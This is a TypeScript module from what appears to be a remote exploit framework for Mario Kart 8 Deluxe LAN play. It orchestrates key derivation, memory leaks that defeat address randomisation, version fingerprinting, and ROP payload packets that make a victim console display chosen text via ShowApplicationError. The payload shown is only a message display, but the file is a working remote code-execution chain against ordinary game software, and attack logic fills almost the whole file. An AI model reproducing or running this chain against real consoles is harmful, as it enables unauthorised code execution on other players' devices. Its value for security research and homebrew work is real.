/**
 * Safe automatic version/profile detection (--version auto, agent311 + live
 * v3.0.5 adjustments) and default clean-return display orchestration.
 *
 * Order (fail-closed):
 *  [0/6] preflight: auto constraints + clean-return display plan, no network
 *  [1/6] shared K_pia derivation (UDP :30000 type-0 query) + piaTickMs wait
 *  [2/6] universal encrypted type-2 type-3 0x4400 W leak (works on v3.0.5
 *        and v4.0.x after K_pia; retries while the host responder warms up)
 *  [3/6] post-K_pia plaintext type-1 type-3 0x4400 probe (family hint;
 *        runs after W so the responder is live; v3 reply routes to the v3
 *        L-5 leak below, silence keeps Chain A; live v3.0.5 can be silent)
 *  [4/6] branch on probe hint:
 *        probe reply (v3 hint): reserve --port-a (echo source A) and --port-b
 *          (source B), then leakV304MainBase with V305_PROFILE (L-5 fill
 *          creations + direct echo); require low12 0x560 and positive
 *          page-aligned main_base; no Chain A.
 *        probe silent: universal profile-independent Chain A raw leak ->
 *          selectAutoProfileByVptr requires exactly one of:
 *            0x560 -> V305_PROFILE (unified 3.0.4/3.0.5, vptr - 0x12d3560)
 *            0x580 -> V400_PROFILE (4.0.0, vptr - 0x12d9580)
 *            0x620 -> V401_PROFILE (4.0.1, vptr - 0x12d8620)
 *          with positive page-aligned main_base; unknown/ambiguous aborts
 *          before any payload packet.
 *  [5/6] default clean-return display using selected profile:
 *        v3 (0x560 / probe reply): NO N-1/K-1/L-3; staged V3-A qword writes
 *        + one V3-B ShowApplicationError(S) call from source B (--port-b).
 *        v4: block-write32 N-1/L-3 rounds + call-trampoline final
 *        ShowApplicationError(S); K-1 once from source B; N-1+L-3 per round.
 *  [6/6] result includes detected profile, family and probe/leak evidence
 */

import { SURVIVABLE_PACKET_GAP_MS } from "../core/constants.ts";
import { bindWithContext, deriveKPia } from "../core/kpia.ts";
import { delay, type Logger } from "../core/logger.ts";
import { probePlaintextType3, type ProbeResult } from "../core/probe.ts";
import { UdpSocket } from "../core/udp.ts";
import type { WValues } from "../core/wire.ts";
import { validateDisplayTextBudget, type ResolvedExploitOptions } from "../options.ts";
import { resolveRuntimeProfile } from "./index.ts";
import type { VersionProfile } from "./types.ts";
import { V305_PROFILE } from "./v305/profile.ts";
import { V400_PROFILE } from "./v400/profile.ts";
import { V401_PROFILE } from "./v401/profile.ts";
import {
  buildV304SurvivableDisplayPlan,
  closeSockets,
  leakV304MainBase,
  sendV304SurvivableDisplayPackets
} from "./v304/exploit.ts";
import { L3_SEQ, leakType3W, runChainALeakRaw, sendK1, sendL3, stageN1Display } from "./v400/exploit.ts";
import { buildV4SurvivableDisplayPlan } from "./v400/rop.ts";

export interface AutoFingerprintSelection {
  profile: VersionProfile;
  mainBase: bigint;
  low12: number;
}

export type V4FingerprintSelection = AutoFingerprintSelection;

function selectProfileByVptr(
  vptr: bigint,
  candidates: readonly VersionProfile[],
  subject: string,
  refusedStages: string
): AutoFingerprintSelection {
  if (vptr <= 0n) {
    throw new Error(`--version auto: invalid leaked vptr 0x${vptr.toString(16)}; refusing ${refusedStages}.`);
  }
  const low12 = Number(vptr & 0xfffn);
  const matches: AutoFingerprintSelection[] = [];
  for (const profile of candidates) {
    if (low12 !== profile.leak.vptrLow12) {
      continue;
    }
    const mainBase = vptr - BigInt(profile.offsets.stationAddressVptr);
    const alignMask = BigInt(profile.leak.mainBaseAlignMask);
    if (mainBase > 0n && (mainBase & alignMask) === 0n) {
      matches.push({ profile, mainBase, low12 });
    }
  }
  if (matches.length === 1) {
    return matches[0];
  }
  const reason = matches.length > 1 ? "ambiguous" : "unknown";
  throw new Error(
    `--version auto: ${reason} MK8DX build: leaked vptr 0x${vptr.toString(16)} low12 0x${low12.toString(16)} ` +
      `does not uniquely match ${subject}; refusing ${refusedStages}. ` +
      "Pass an explicit --version profile only if you have verified the image."
  );
}

/**
 * Pure v4-only fingerprint selector: matches 4.0.0 (low12 0x580) or 4.0.1
 * (low12 0x620). v3 0x560/unknown/misaligned vptrs are rejected (kept for
 * explicit v4 selection/diagnostics; auto uses selectAutoProfileByVptr).
 */
export function selectV4ProfileByVptr(vptr: bigint): V4FingerprintSelection {
  return selectProfileByVptr(
    vptr,
    [V400_PROFILE, V401_PROFILE],
    "4.0.0 (0x580) or 4.0.1 (0x620; v3.x 0x560 is rejected on the v4 path)",
    "N-1/K-1/L-3"
  );
}

/**
 * Pure auto fingerprint selector: accepts the unified v3 profile on low12
 * 0x560 (V305_PROFILE, main_base = vptr - 0x12d3560; valid for 3.0.4/3.0.5),
 * 4.0.0 on 0x580 and 4.0.1 on 0x620. Requires a unique match and positive
 * page-aligned main_base; unknown/ambiguous/misaligned leaks throw fail-closed
 * before any payload packet (B-1 or N-1/K-1/L-3).
 */
export function selectAutoProfileByVptr(vptr: bigint): AutoFingerprintSelection {
  return selectProfileByVptr(
    vptr,
    [V305_PROFILE, V400_PROFILE, V401_PROFILE],
    "3.0.4/3.0.5 (0x560 unified v3 profile), 4.0.0 (0x580), or 4.0.1 (0x620)",
    "B-1/N-1/K-1/L-3"
  );
}

export type AutoFamily = "v3" | "v4-candidate";

export interface AutoExploitResult {
  /** Selected profile id: unified v3 "3.0.5" (valid for 3.0.4/3.0.5), "4.0.0" or "4.0.1". */
  profileId: string;
  /** Final selected family (v3 for 0x560, v4-candidate for 0x580/0x620); see probe for probe evidence. */
  family: AutoFamily;
  probe: ProbeResult;
  detectionEvidence: string;
  kPia: Buffer;
  tail: Buffer;
  w: WValues;
  vptr: bigint;
  mainBase: bigint;
  low12: number;
  payloadLength: number;
  bodyLen: number;
  packetLength: number;
  storeCount: number;
  // v3 branch fields
  b1PacketLength?: number;
  b1PayloadLength?: number;
  innerLen?: number;
  maxStores?: number;
  scratch?: bigint;
  showApplicationError?: bigint;
  call3Gadget?: bigint;
  // v4 branch fields
  l3PacketLength?: number;
  l3PayloadLength?: number;
  framesUsed?: number;
  maxFrames?: number;
  // clean-return display fields
  displayChunks?: number;
  displayCallTarget?: bigint;
  displayCallArg?: bigint;
  displayTrampoline?: bigint;
  displayBlockWrite?: bigint;
  displayRounds?: Array<{
    kind: string;
    version: number;
    seq: bigint;
    chunks: number;
    n1PacketLength: number;
    l3PacketLength: number;
    displayRecord?: number;
  }>;
  packetsSent?: number;
  stagingPackets?: number;
  callTarget?: bigint;
  callArg?: bigint;
  popG2?: bigint;
  scratchRelative?: bigint;
  bodyVersion?: number;
}

export interface AutoDeps {
  probePlaintextType3: typeof probePlaintextType3;
  deriveKPia: typeof deriveKPia;
  leakType3W: typeof leakType3W;
  leakV304MainBase: typeof leakV304MainBase;
  runChainALeakRaw: typeof runChainALeakRaw;
  selectAutoProfileByVptr: typeof selectAutoProfileByVptr;
  stageN1Display: typeof stageN1Display;
  sendK1: typeof sendK1;
  sendL3: typeof sendL3;
  /** v3 display sender; defaults to the production V3-A/V3-B clean-return display. */
  sendV3Display: typeof sendV304SurvivableDisplayPackets;
  /** Human-readable description used in the v3 [5/6] pre-display log line. */
  v3DisplayDescription: string;
  /** Optional override for the v3 [6/6] completion log line. */
  v3DoneDescription: string | null;
  /** Optional fail-closed check invoked with the resolved runtime profile before any display stage. */
  enforceDisplayProfile: ((profile: VersionProfile) => void) | null;
  createUdpSocket: () => UdpSocket;
  bindWithContext: typeof bindWithContext;
  delay: typeof delay;
}

const DEFAULT_V3_DISPLAY_DESCRIPTION =
  "staging ApplicationErrorArg via V3-A clean writes then V3-B ShowApplicationError(S)";

function defaultAutoDeps(): AutoDeps {
  return {
    probePlaintextType3,
    deriveKPia,
    leakType3W,
    leakV304MainBase,
    runChainALeakRaw,
    selectAutoProfileByVptr,
    stageN1Display,
    sendK1,
    sendL3,
    sendV3Display: sendV304SurvivableDisplayPackets,
    v3DisplayDescription: DEFAULT_V3_DISPLAY_DESCRIPTION,
    v3DoneDescription: null,
    enforceDisplayProfile: null,
    createUdpSocket: () => new UdpSocket(),
    bindWithContext,
    delay
  };
}

async function closeQuietly(socket: UdpSocket | null): Promise<void> {
  if (!socket) return;
  try {
    await socket.close();
  } catch {
    // Ignore cleanup errors.
  }
}

export async function runExploitAuto(
  options: ResolvedExploitOptions,
  logger: Logger,
  overrides: Partial<AutoDeps> = {}
): Promise<AutoExploitResult> {
  const deps: AutoDeps = { ...defaultAutoDeps(), ...overrides };
  validateDisplayTextBudget(options);

  // Preflight pure clean-return display plans for both v3 and v4 before network.
  const v3Preflight = buildV304SurvivableDisplayPlan(options, V305_PROFILE, 0n);
  const v4Preflight = buildV4SurvivableDisplayPlan(options.text, 0n, V401_PROFILE);
  logger.info(
    `[0/6] auto preflight: payload=clean-return-display ` +
      `target=${options.targetHost}:${options.piaPort} browse=:${options.browsePort} ` +
      `victimLanIp=${options.victimLanIp} broadcast=${options.broadcastIp} sourceIp=${options.sourceIp} ` +
      `portsA/B=${options.portA}/${options.portB} probe=${options.probeAttempts}x${options.probeTimeoutMs}ms`
  );
  logger.debug(
    `[0/6] text=${JSON.stringify(options.text)} (${Buffer.byteLength(options.text, "ascii")} bytes), ` +
      `v3-display V3-A staging qwords=${v3Preflight.stagePackets.length} ` +
      `inner_len=0x${v3Preflight.callResult.innerLen.toString(16)} body=0x${v3Preflight.callResult.bodyLen.toString(16)} ` +
      `raw=0x${v3Preflight.callResult.rawLen.toString(16)}; ` +
      `v4-display chunks=${v4Preflight.chunks.length} rounds=${v4Preflight.totalRounds} ` +
      `kinds=[${v4Preflight.rounds.map((r) => `${r.kind}@0x${r.version.toString(16)}`).join(",")}] ` +
      `scratch=main+0x${v4Preflight.scratchRelative.toString(16)} ` +
      `blockWrite32=main+0x${(V401_PROFILE.offsets.blockWrite32 ?? 0).toString(16)} ` +
      `callTrampoline=main+0x${(V401_PROFILE.offsets.callTrampoline ?? 0).toString(16)}`
  );

  let socketA: UdpSocket | null = null;
  let socketB: UdpSocket | null = null;
  const keepAlive: UdpSocket[] = [];

  try {
    // [1/6] Shared K_pia derivation first (identical for v3/v4), then wait
    // for the Pia worker tick to install the derived key.
    logger.info("[1/6] Deriving K_pia from UDP :30000 active type-0 query...");
    const { kPia, tail, replyCount } = await deps.deriveKPia(options, logger, {
      stageLabel: "[1/6]",
      attempts: options.browseAttempts,
      retryGapMs: 250
    });
    logger.info(
      `[1/6] K_pia=${kPia.toString("hex")} (from ${replyCount} tail repl${replyCount === 1 ? "y" : "ies"}, ` +
        `tail=${tail.toString("hex")})`
    );
    logger.debug(`[1/6] Waiting ${options.piaTickMs} ms for Pia worker tick to install derived K_pia...`);
    await deps.delay(options.piaTickMs);

    // [2/6] Universal post-K_pia encrypted type-2 type-3 W leak. This also
    // confirms the LAN Play host type-3 responder is live before probing.
    logger.info(`[2/6] Leaking LAN type-3 W values via encrypted type-2 0x4400 on :${options.piaPort}...`);
    const w = await deps.leakType3W(options, kPia, logger, "[2/6]");

    // [3/6] Post-W plaintext probe: family hint with the type-3 responder
    // already confirmed active. A v3 reply routes to the v3 L-5
    // fill/direct-echo leak; silence keeps universal Chain A.
    logger.info(
      `[3/6] Probing plaintext Pia type-1 type-3 0x4400 request (ports 0xc000..0xc003, flags 0x01, 4x 0x4c) ` +
        `to ${options.targetHost}:${options.piaPort} from ${options.sourceIp}:ephemeral ` +
        `(${options.probeAttempts} attempt(s) x ${options.probeTimeoutMs} ms; post-K_pia hint, not a gate)...`
    );
    const probe = await deps.probePlaintextType3(options, logger, "[3/6]");
    let probeEvidence: string;
    if (probe.reply) {
      probeEvidence =
        `probe reply type=${probe.type ?? "?"} from ${probe.source ?? "?"} len=0x${(probe.length ?? 0).toString(16)} ` +
        `on attempt ${probe.attempts}`;
      logger.info(
        `[3/6] Probe reply from ${probe.source ?? "?"} len=0x${(probe.length ?? 0).toString(16)} ` +
          `type=${probe.type ?? "?"} -> family hint=v3 (plaintext type-1 accepted after K_pia); ` +
          "routing to v3 L-5 fill/direct-echo main-base leak (no Chain A)"
      );
    } else {
      probeEvidence = `probe silent after ${probe.attempts}x${probe.timeoutMs} ms`;
      logger.info(
        `[3/6] Probe: no valid Pia reply after ${probe.attempts}x${probe.timeoutMs} ms -> family hint=v4 candidate ` +
          "(probe is not authoritative: v3.0.5 can be silent here; final selection uses Chain A leak vptr low12)"
      );
    }

    // [4/6] Family routing after the shared W leak:
    //   probe reply (v3 hint): L-5 fill/direct-echo main-base leak with
    //     V305_PROFILE from reserved --port-a/--port-b sockets; no Chain A.
    //   probe silent: universal profile-independent Chain A raw leak +
    //     fail-closed fingerprint selection.
    let vptr: bigint;
    let profile: VersionProfile;
    let mainBase: bigint;
    let low12: number;
    let evidence: string;

    if (probe.reply) {
      logger.info(
        `[4/6] Probe reply v3 hint: reserving source A ${options.sourceIp}:${options.portA} (echo) and ` +
          `source B ${options.sourceIp}:${options.portB}, then leaking main_base via L-5 fill creations + direct ` +
          `echo with profile ${V305_PROFILE.id} (no Chain A)...`
      );
      socketA = deps.createUdpSocket();
      await deps.bindWithContext(socketA, options.sourceIp, options.portA, "source A");
      socketB = deps.createUdpSocket();
      await deps.bindWithContext(socketB, options.sourceIp, options.portB, "source B");
      logger.debug(`[4/6] Reserved echo source A on ${socketA.boundAddress()}; source B on ${socketB.boundAddress()}`);
      const leak = await deps.leakV304MainBase(options, kPia, w, logger, V305_PROFILE, keepAlive, socketA, "[4/6]");
      vptr = leak.vptr;
      profile = V305_PROFILE;
      mainBase = leak.mainBase;
      low12 = Number(vptr & 0xfffn);
      if (
        low12 !== V305_PROFILE.leak.vptrLow12 ||
        mainBase <= 0n ||
        (mainBase & BigInt(V305_PROFILE.leak.mainBaseAlignMask)) !== 0n
      ) {
        throw new Error(
          `--version auto: v3 L-5 direct-echo fingerprint mismatch: leaked vptr 0x${vptr.toString(16)} ` +
            `low12 0x${low12.toString(16)} does not match profile ${V305_PROFILE.id} ` +
            `(expected 0x${V305_PROFILE.leak.vptrLow12.toString(16)} with positive page-aligned main_base); ` +
            "refusing V3-A/V3-B clean-return display."
        );
      }
      evidence = `${probeEvidence}; L-5 vptr low12=0x${low12.toString(16)} -> profile ${profile.id}`;
      logger.info(
        `[4/6] L-5 vptr=0x${vptr.toString(16)} low12=0x${low12.toString(16)} matches profile ${profile.id} ` +
          `(stationAddressVptr=0x${profile.offsets.stationAddressVptr.toString(16)}) -> ` +
          `main_base=0x${mainBase.toString(16)}; selected ${profile.id} before clean-return display ` +
          "(v3: no N-1/K-1/L-3; V3-A/V3-B)"
      );
    } else {
      logger.info(
        `[4/6] Running profile-independent Chain A raw leak from source A ${options.sourceIp}:${options.portA}...`
      );
      const raw = await deps.runChainALeakRaw(options, kPia, w, logger, "[4/6]");
      socketA = raw.socketA;
      const selection = deps.selectAutoProfileByVptr(raw.vptr);
      vptr = raw.vptr;
      profile = selection.profile;
      mainBase = selection.mainBase;
      low12 = selection.low12;
      evidence = `${probeEvidence}; ChainA vptr low12=0x${low12.toString(16)} -> profile ${profile.id}`;
      logger.info(
        `[4/6] vptr=0x${vptr.toString(16)} low12=0x${low12.toString(16)} matches profile ${profile.id} ` +
          `(stationAddressVptr=0x${profile.offsets.stationAddressVptr.toString(16)}) -> ` +
          `main_base=0x${mainBase.toString(16)}; selected ${profile.id} before clean-return display ` +
          `(${profile.chain === "v304-b1-rop" ? "v3: no N-1/K-1/L-3; V3-A/V3-B" : "v4: N-1/L-3 display rounds"})`
      );
    }

    const selectedFamily: AutoFamily = profile.chain === "v304-b1-rop" ? "v3" : "v4-candidate";
    const runtimeProfile = resolveRuntimeProfile(profile, mainBase);
    if (runtimeProfile !== profile) {
      logger.info(
        `[4/6] Switch 2 BC layout detected (main_base low16=0x${(mainBase & 0xffffn).toString(16)}): ` +
          `sdk_base=main+0x${runtimeProfile.sdkBaseFromMain.toString(16)} ` +
          `(native 0x${profile.sdkBaseFromMain.toString(16)} + Switch 2 compat modules)`
      );
    }
    deps.enforceDisplayProfile?.(runtimeProfile);

    if (profile.chain === "v304-b1-rop") {
      // v3 family (unified profile valid for 3.0.4 and 3.0.5): never send
      // N-1/K-1/L-3; stage ApplicationErrorArg with V3-A and call V3-B.
      logger.info(
        `[5/6] Selected unified v3 profile ${profile.id} (valid for 3.0.4/3.0.5); skipping N-1/K-1/L-3, ` +
          `${deps.v3DisplayDescription}...`
      );
      if (socketB === null) {
        socketB = deps.createUdpSocket();
        await deps.bindWithContext(socketB, options.sourceIp, options.portB, "source B");
        logger.debug(`[5/6] Fresh source B bound on ${socketB.boundAddress()}`);
      } else {
        logger.debug(`[5/6] Using reserved source B on ${socketB.boundAddress()}`);
      }
      const summary = await deps.sendV3Display(
        options,
        runtimeProfile,
        socketB,
        mainBase,
        logger,
        "[5/6]",
        deps.delay
      );
      if (deps.v3DoneDescription !== null) {
        logger.info(`[6/6] Done: auto selected profile ${profile.id} (family=v3): ${deps.v3DoneDescription}`);
      } else {
        logger.info(
          `[6/6] Done: auto selected profile ${profile.id} (family=v3) and sent ${summary.stagingPackets} V3-A ` +
            `clean writes + 1 V3-B ShowApplicationError call (packets=${summary.packetsSent}); no N-1/K-1/L-3; ` +
            "applet blocks while open, game resumes cleanly after dismissal."
        );
      }
      return {
        profileId: profile.id,
        family: selectedFamily,
        probe,
        detectionEvidence: evidence,
        kPia,
        tail,
        w,
        vptr,
        mainBase,
        low12,
        payloadLength: summary.callResult.payload.length,
        bodyLen: summary.bodyLen,
        packetLength: summary.lastPacketLength,
        storeCount: summary.stagingPackets,
        b1PacketLength: summary.callPacketLength,
        b1PayloadLength: summary.callResult.payload.length,
        innerLen: summary.innerLen,
        maxStores: 13,
        scratch: summary.scratch,
        showApplicationError: summary.callTarget,
        call3Gadget: summary.callResult.call3Gadget,
        packetsSent: summary.packetsSent,
        stagingPackets: summary.stagingPackets,
        callTarget: summary.callTarget,
        callArg: summary.callArg,
        popG2: summary.callResult.popG2,
        scratchRelative: summary.scratchRelative
      };
    }

    // v4 branch (0x580 4.0.0 or 0x620 4.0.1): default clean-return display
    // rounds (block-write32 N-1/L-3 staging + call-trampoline final call).
    const displayPlan = buildV4SurvivableDisplayPlan(options.text, mainBase, runtimeProfile);
    logger.info(
      `[5/6] Running clean-return display rounds: chunks=${displayPlan.chunks.length}, rounds=${displayPlan.totalRounds} ` +
        `(${displayPlan.rounds.map((r) => `${r.kind}@0x${r.version.toString(16)}`).join(", ")}), ` +
        `scratch=0x${displayPlan.scratchAbs.toString(16)}; staging N-1 round 1 before source B/K-1...`
    );
    await deps.stageN1Display(options, mainBase, logger, runtimeProfile, displayPlan.rounds[0], "[5/6]");
    socketB = deps.createUdpSocket();
    await deps.bindWithContext(socketB, options.sourceIp, options.portB, "source B");
    logger.debug(`[5/6] Fresh source B bound on ${socketB.boundAddress()}`);
    await deps.sendK1(options, kPia, w, socketB, logger, "[5/6]");

    const displayRoundsResult: Array<{
      kind: string;
      version: number;
      seq: bigint;
      chunks: number;
      n1PacketLength: number;
      l3PacketLength: number;
      displayRecord?: number;
    }> = [];
    let lastL3: { packetLength: number } | null = null;
    let lastRop: { payload: Buffer; body: Buffer; framesUsed: number; storeCount: number } | null = null;
    for (let r = 0; r < displayPlan.rounds.length; r += 1) {
      const round = displayPlan.rounds[r];
      if (r > 0) {
        logger.info(
          `[5/6] Re-staging N-1 display round ${r + 1}/${displayPlan.totalRounds} (${round.kind}, ` +
            `version 0x${round.version.toString(16)}) after clean L-3 return (H/P N-1 repeatability)...`
        );
        await deps.stageN1Display(options, mainBase, logger, runtimeProfile, round, "[5/6]");
      }
      const seq = L3_SEQ + round.seqOffset;
      const postDelay = r === displayPlan.rounds.length - 1 ? options.waitMs : SURVIVABLE_PACKET_GAP_MS;
      const l3Round = await deps.sendL3(
        options,
        kPia,
        round.l3Result,
        mainBase,
        socketB,
        logger,
        runtimeProfile,
        "[6/6]",
        seq,
        postDelay
      );
      lastL3 = l3Round;
      lastRop = round.l3Result;
      displayRoundsResult.push({
        kind: round.kind,
        version: round.version,
        seq,
        chunks: round.chunks.length,
        n1PacketLength: round.n1.length,
        l3PacketLength: l3Round.packetLength,
        displayRecord: round.displayRecord
      });
    }
    logger.info(
      `[6/6] Done: auto selected profile ${profile.id} (family=v4-candidate) and sent clean-return display ` +
        `rounds=${displayPlan.totalRounds} chunks=${displayPlan.chunks.length} ` +
        `(${displayPlan.rounds.map((r) => `${r.kind}@v0x${r.version.toString(16)}/seq0x${(L3_SEQ + r.seqOffset).toString(16)}`).join(", ")}); ` +
        `Error applet displays ${JSON.stringify(options.text)}; after dismissal call trampoline returns cleanly ` +
        "to helper/update (UI responsive; no park loop)."
    );
    logger.info(
      "Note: repeated N-1 browse staging after K-1/clean L-3 return is H/P; helper zero status writes " +
        "job+0xdb4..0xdbc are H/P benign; Error applet custom-text rendering is H/P; validate on Ryujinx."
    );
    return {
      profileId: profile.id,
      family: selectedFamily,
      probe,
      detectionEvidence: evidence,
      kPia,
      tail,
      w,
      vptr,
      mainBase,
      low12,
      payloadLength: lastRop!.payload.length,
      bodyLen: lastRop!.body.length,
      packetLength: lastL3!.packetLength,
      storeCount: lastRop!.storeCount,
      l3PacketLength: lastL3!.packetLength,
      l3PayloadLength: lastRop!.payload.length,
      framesUsed: lastRop!.framesUsed,
      maxFrames: 11,
      displayChunks: displayPlan.chunks.length,
      displayCallTarget: mainBase + BigInt(runtimeProfile.offsets.showApplicationError),
      displayCallArg: displayPlan.scratchAbs,
      displayTrampoline: mainBase + BigInt(runtimeProfile.offsets.callTrampoline ?? 0),
      displayBlockWrite: mainBase + BigInt(runtimeProfile.offsets.blockWrite32 ?? 0),
      displayRounds: displayRoundsResult,
      packetsSent: displayPlan.totalRounds * 2 + 1,
      bodyVersion: displayPlan.rounds[displayPlan.rounds.length - 1].version
    };
  } finally {
    await closeSockets(keepAlive);
    await closeQuietly(socketB);
    await closeQuietly(socketA);
  }
}
